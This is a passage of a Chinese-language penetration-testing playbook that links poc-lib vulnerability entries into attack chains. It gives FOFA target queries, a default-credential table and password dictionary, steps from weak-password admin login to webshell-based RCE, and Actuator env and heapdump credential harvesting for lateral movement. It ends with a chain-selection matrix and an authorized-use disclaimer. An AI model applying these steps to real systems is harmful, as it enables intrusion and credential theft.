> **说明**: poc-lib 中弱口令类型共 196 条记录，是 P3 优先级漏洞类型。HertzBeat 默认密码 (ID 23) 是典型案例。

### 逐步执行逻辑

1. **目标定位**:
   - 使用 FOFA 定位目标系统:
     ```
     title="HertzBeat"              -- HertzBeat
     title="XXL-JOB"                -- XXL-JOB
     app="Apache-ShenYu"            -- Apache ShenYu
     body="login" && port="8080"    -- 通用后台
     ```

2. **弱口令尝试**:

   **常见默认凭证表**:

   | 产品 | 默认用户名 | 默认密码 |
   |------|-----------|---------|
   | HertzBeat | admin | admin |
   | XXL-JOB | admin | 123456 |
   | Tomcat管理 | tomcat | tomcat |
   | WebLogic | weblogic | weblogic |
   | Apache ShenYu | admin | 123456 |
   | Nacos | nacos | nacos |
   | Grafana | admin | admin |
   | Jenkins | - | - (无默认) |
   | 通用尝试 | admin | admin/123456/password/admin123 |

3. **HertzBeat 弱口令利用 (ID 23)**:
   - 访问 HertzBeat 登录页面
   - 使用默认凭证 `admin / admin` 登录
   - 获取管理员权限

4. **管理员功能利用**:
   - 登录后浏览后台功能，寻找:
     - **文件上传**: 头像上传、附件上传
     - **命令执行**: 系统监控、脚本执行
     - **模板编辑**: 自定义模板、主题编辑
     - **SQL执行**: 数据库管理功能
     - **定时任务**: 添加恶意定时任务

5. **RCE 实现**:
   - **文件上传**: 上传 webshell 到可执行目录
   - **命令执行**: 直接使用后台命令执行功能
   - **代码执行**: 利用后台的脚本/代码执行功能 (如 Groovy, JavaScript)
   - **定时任务**: 添加执行系统命令的定时任务

6. **验证**: 执行 `id` / `whoami` 确认权限

### 常见弱口令字典

```
# 高频默认密码
admin/admin
admin/123456
admin/password
admin/admin123
admin/admin888
admin/admin@123
test/test
root/root
guest/guest
user/user

# 产品特定默认密码
nacos/nacos
tomcat/tomcat
weblogic/weblogic
hertzbeat/admin
xxl-job/123456
```

### 来源参考 URL

- 弱口令: https://github.com/yangyu91/poc-lib/blob/main/by_type/弱口令.md (搜索 ID 23)
- RCE: https://github.com/yangyu91/poc-lib/blob/main/by_type/RCE.md
- 文件上传: https://github.com/yangyu91/poc-lib/blob/main/by_type/文件上传.md

---

## Chain 10: 未授权访问 → 敏感信息 → 横向移动

### 链描述

发现目标系统中无需认证即可访问的敏感端点，获取配置信息、用户数据、系统信息等敏感数据，然后利用这些信息进行横向移动或进一步利用。

### 流程图

```
[未授权访问]            [敏感信息获取]            [横向移动]
    |                       |                       |
    v                       v                       v
发现无需认证端点  --->  获取敏感信息  --->  内网横向移动
    |                       |                       |
    v                       v                       v
/api/config             配置信息              其他系统利用
/api/users              用户数据              凭证复用
/actuator               系统信息              内网渗透
```

### 前提条件

- 目标系统存在未授权可访问的敏感端点
- 端点暴露的信息有价值 (配置、凭证、用户数据)
- 获取的信息可用于进一步利用

### POC ID 映射

| 步骤 | POC ID | 漏洞类型 | 产品/目标 | 来源 URL |
|------|--------|---------|----------|----------|
| 未授权访问 | 93 | 未授权访问 | 明源云ERP | https://github.com/yangyu91/poc-lib/blob/main/by_type/未授权访问.md |
| 配置暴露 | 93 | 未授权访问 | 明源云ERP | 同上 |
| 横向移动 | - | 多种类型 | 内网系统 | 多个来源 |

> **说明**: poc-lib 中未授权访问类型共 234 条记录，是 P3 优先级漏洞类型。明源云ERP未授权访问 (ID 93) 是典型案例。

### 逐步执行逻辑

1. **未授权端点发现**:
   - 使用 FOFA 定位目标系统
   - 尝试访问常见未授权端点:

   **Spring Boot Actuator**:
   ```
   /actuator                    -- Actuator列表
   /actuator/env                -- 环境变量(含密码)
   /actuator/heapdump           -- 堆转储(含内存数据)
   /actuator/mappings           -- URL映射
   /actuator/configprops        -- 配置属性
   /actuator/trace              -- 请求追踪
   ```

   **常见未授权接口**:
   ```
   /api/config                  -- 配置接口
   /api/users                   -- 用户列表
   /api/system/info             -- 系统信息
   /api/debug                   -- 调试信息
   /swagger-ui.html             -- API文档
   /druid/index.html            -- Druid监控
   /console                     -- 管理控制台
   ```

2. **明源云ERP 未授权访问 (ID 93)**:
   - 定位明源云ERP系统
   - 访问未授权配置接口
   - 获取系统配置和敏感信息

3. **敏感信息提取**:
   - **Actuator env**: 提取数据库密码、Redis密码、API密钥
   - **Actuator heapdump**: 分析堆转储提取内存中的凭证
   - **用户列表**: 获取用户名用于后续爆破或凭证填充
   - **Swagger文档**: 获取所有API接口信息用于进一步测试
   - **Druid监控**: 获取SQL执行记录、数据源配置

4. **信息分析与利用**:
   - 从配置信息中提取:
     - 数据库连接凭证 → 数据库直连
     - Redis地址和密码 → Redis未授权利用
     - 内网服务地址 → 内网探测
     - API Key/Token → API接口调用
   - 从用户列表中提取:
     - 用户名 → 弱口令爆破
     - 邮箱 → 钓鱼/密码重置
   - 从 Swagger 文档中:
     - 发现更多API接口 → 逐个测试
     - 发现高危接口 (文件上传、命令执行)

5. **横向移动**:
   - 使用获取的凭证尝试登录其他系统 (凭证复用)
   - 使用获取的内网信息进行内网探测
   - 使用 API Key 调用内部 API
   - 使用数据库凭证连接数据库

6. **验证**: 确认敏感信息获取成功，横向移动有效

### 常见未授权端点速查

| 端点路径 | 产品/框架 | 可获取信息 |
|----------|----------|-----------|
| `/actuator/env` | Spring Boot | 环境变量, 密码, 密钥 |
| `/actuator/heapdump` | Spring Boot | 内存转储, 凭证 |
| `/druid/index.html` | Druid | SQL记录, 数据源 |
| `/swagger-ui.html` | Swagger | API文档 |
| `/api/v1/users` | 通用API | 用户列表 |
| `/api/config` | 通用API | 系统配置 |
| `/console` | 通用 | 管理控制台 |
| `/phpinfo.php` | PHP | PHP配置信息 |
| `/server-status` | Apache | 服务器状态 |
| `/.well-known/` | 通用 | 服务发现信息 |

### 来源参考 URL

- 未授权访问: https://github.com/yangyu91/poc-lib/blob/main/by_type/未授权访问.md (搜索 ID 93)
- 信息泄露: https://github.com/yangyu91/poc-lib/blob/main/by_type/信息泄露.md
- RCE: https://github.com/yangyu91/poc-lib/blob/main/by_type/RCE.md

---

## 攻击链选择决策矩阵

根据初始访问条件和目标环境，选择最优攻击链:

```
INPUT: 目标信息 + 初始条件
  |
  +--> 是否已知产品有反序列化漏洞?
  |      YES --> Chain 5 (反序列化 → 直接RCE)
  |      NO  --> 继续
  |
  +--> 是否存在文件上传功能?
  |      YES --> 是否需要认证?
  |              YES --> 是否有认证绕过/弱口令?
  |                      YES --> Chain 6 (认证绕过/弱口令 → 文件上传 → RCE)
  |                      NO  --> 继续
  |              NO  --> Chain 6 (文件上传 → Webshell → RCE)
  |      NO  --> 继续
  |
  +--> 是否存在SQL注入?
  |      YES --> 数据库有FILE权限?
  |              YES --> Chain 7 (SQLi → 文件写入 → RCE)
  |              NO  --> Chain 1 (认证绕过 → SQLi → RCE) 或读取凭证
  |      NO  --> 继续
  |
  +--> 是否存在弱口令/默认密码?
  |      YES --> Chain 9 (弱口令 → 管理员访问 → RCE)
  |      NO  --> 继续
  |
  +--> 是否存在未授权访问端点?
  |      YES --> Chain 10 (未授权 → 敏感信息 → 横向移动)
  |      NO  --> 继续
  |
  +--> 是否存在信息泄露?
  |      YES --> Chain 2 (信息泄露 → 凭证窃取 → 登录 → RCE)
  |      NO  --> 继续
  |
  +--> 是否存在文件读取漏洞?
  |      YES --> Chain 3 (文件读取 → 配置提取 → 内网访问)
  |      NO  --> 继续
  |
  +--> 是否存在SSRF漏洞?
  |      YES --> Chain 4 (SSRF → 内网服务利用)
  |      NO  --> 继续
  |
  +--> 是否存在XXE漏洞?
         YES --> Chain 8 (XXE → 文件读取 → SSRF)
         NO  --> 重新评估目标，扩大攻击面
```

### 攻击链优先级排序 (按利用价值)

| 优先级 | 攻击链 | 步骤数 | 利用难度 | 影响 |
|--------|--------|--------|---------|------|
| P0 | Chain 5: 反序列化 → RCE | 1步 | 低 | 直接RCE |
| P0 | Chain 6: 文件上传 → RCE | 2步 | 中 | RCE |
| P1 | Chain 7: SQLi → 文件写入 → RCE | 2步 | 中 | RCE |
| P1 | Chain 1: 认证绕过 → SQLi → RCE | 3步 | 中高 | RCE |
| P1 | Chain 9: 弱口令 → 管理员 → RCE | 2步 | 低 | RCE |
| P2 | Chain 2: 信息泄露 → 凭证 → 登录 → RCE | 3步 | 中 | RCE |
| P2 | Chain 4: SSRF → 内网利用 | 2步 | 中高 | RCE/信息 |
| P3 | Chain 3: 文件读取 → 配置 → 内网 | 2步 | 中 | 信息/内网 |
| P3 | Chain 8: XXE → 文件读取 → SSRF | 2步 | 中 | 信息/SSRF |
| P3 | Chain 10: 未授权 → 信息 → 横向移动 | 2步 | 低 | 信息/横向 |

### 攻击链组合策略

在实际渗透中，多个攻击链可以组合使用:

```
Chain 10 (未授权访问) 
    --> Chain 2 (信息泄露 → 凭证窃取) 
        --> Chain 9 (弱口令登录) 
            --> Chain 6 (文件上传 → RCE)
                --> Chain 3 (文件读取 → 内网配置)
                    --> Chain 4 (SSRF → 内网服务)
```

**组合原则**:
1. 从信息收集类链开始 (Chain 10, Chain 2)
2. 过渡到访问获取类链 (Chain 9, Chain 1)
3. 以 RCE 类链为目标 (Chain 5, Chain 6, Chain 7)
4. 获取 RCE 后使用内网类链扩展 (Chain 3, Chain 4)

---

## poc-lib 漏洞类型统计参考

| 漏洞类型 | 条目数 | 优先级 | 典型攻击链 |
|----------|--------|--------|-----------|
| RCE | 1860 | P0 | Chain 5, 6, 7 终点 |
| 反序列化 | 139 | P0 | Chain 5 起点 |
| SQL注入 | 1630 | P1 | Chain 1, 7 起点 |
| 文件上传 | 698 | P1 | Chain 6 起点 |
| 命令注入 | 61 | P1 | 直接RCE |
| 文件读取 | 1173 | P2 | Chain 3 起点 |
| 认证绕过 | 141 | P2 | Chain 1 起点 |
| 权限绕过 | 47 | P2 | Chain 1 变体 |
| 未授权访问 | 234 | P3 | Chain 10 起点 |
| 信息泄露 | 488 | P3 | Chain 2 起点 |
| SSRF | 91 | P3 | Chain 4 起点 |
| 弱口令 | 196 | P3 | Chain 9 起点 |
| XXE | 57 | P4 | Chain 8 起点 |
| SSTI | 19 | P4 | 直接RCE |
| XSS | 33 | P4 | 会话劫持 |

---

## 来源参考汇总

| 漏洞类型 | poc-lib 来源 URL |
|----------|-----------------|
| RCE | https://github.com/yangyu91/poc-lib/blob/main/by_type/RCE.md |
| 反序列化 | https://github.com/yangyu91/poc-lib/blob/main/by_type/反序列化.md |
| SQL注入 | https://github.com/yangyu91/poc-lib/blob/main/by_type/SQL注入.md |
| 文件上传 | https://github.com/yangyu91/poc-lib/blob/main/by_type/文件上传.md |
| 命令注入 | https://github.com/yangyu91/poc-lib/blob/main/by_type/命令注入.md |
| 文件读取 | https://github.com/yangyu91/poc-lib/blob/main/by_type/文件读取.md |
| 认证绕过 | https://github.com/yangyu91/poc-lib/blob/main/by_type/认证绕过.md |
| 权限绕过 | https://github.com/yangyu91/poc-lib/blob/main/by_type/权限绕过.md |
| 未授权访问 | https://github.com/yangyu91/poc-lib/blob/main/by_type/未授权访问.md |
| 信息泄露 | https://github.com/yangyu91/poc-lib/blob/main/by_type/信息泄露.md |
| SSRF | https://github.com/yangyu91/poc-lib/blob/main/by_type/SSRF.md |
| 弱口令 | https://github.com/yangyu91/poc-lib/blob/main/by_type/弱口令.md |
| XXE | https://github.com/yangyu91/poc-lib/blob/main/by_type/XXE.md |
| SSTI | https://github.com/yangyu91/poc-lib/blob/main/by_type/SSTI.md |
| XSS | https://github.com/yangyu91/poc-lib/blob/main/by_type/XSS.md |
| 索引 | https://github.com/yangyu91/poc-lib/blob/main/INDEX.md |

---

> **声明**: 本指南仅供授权安全研究和测试使用。所有攻击链技术仅限在已获授权的测试环境中使用。源数据来自 poc-lib (https://github.com/yangyu91/poc-lib)，原始声明为"仅供安全研究、漏洞复现与已获授权的测试使用"。在执行任何攻击链前，务必确认已获得目标系统的书面授权。
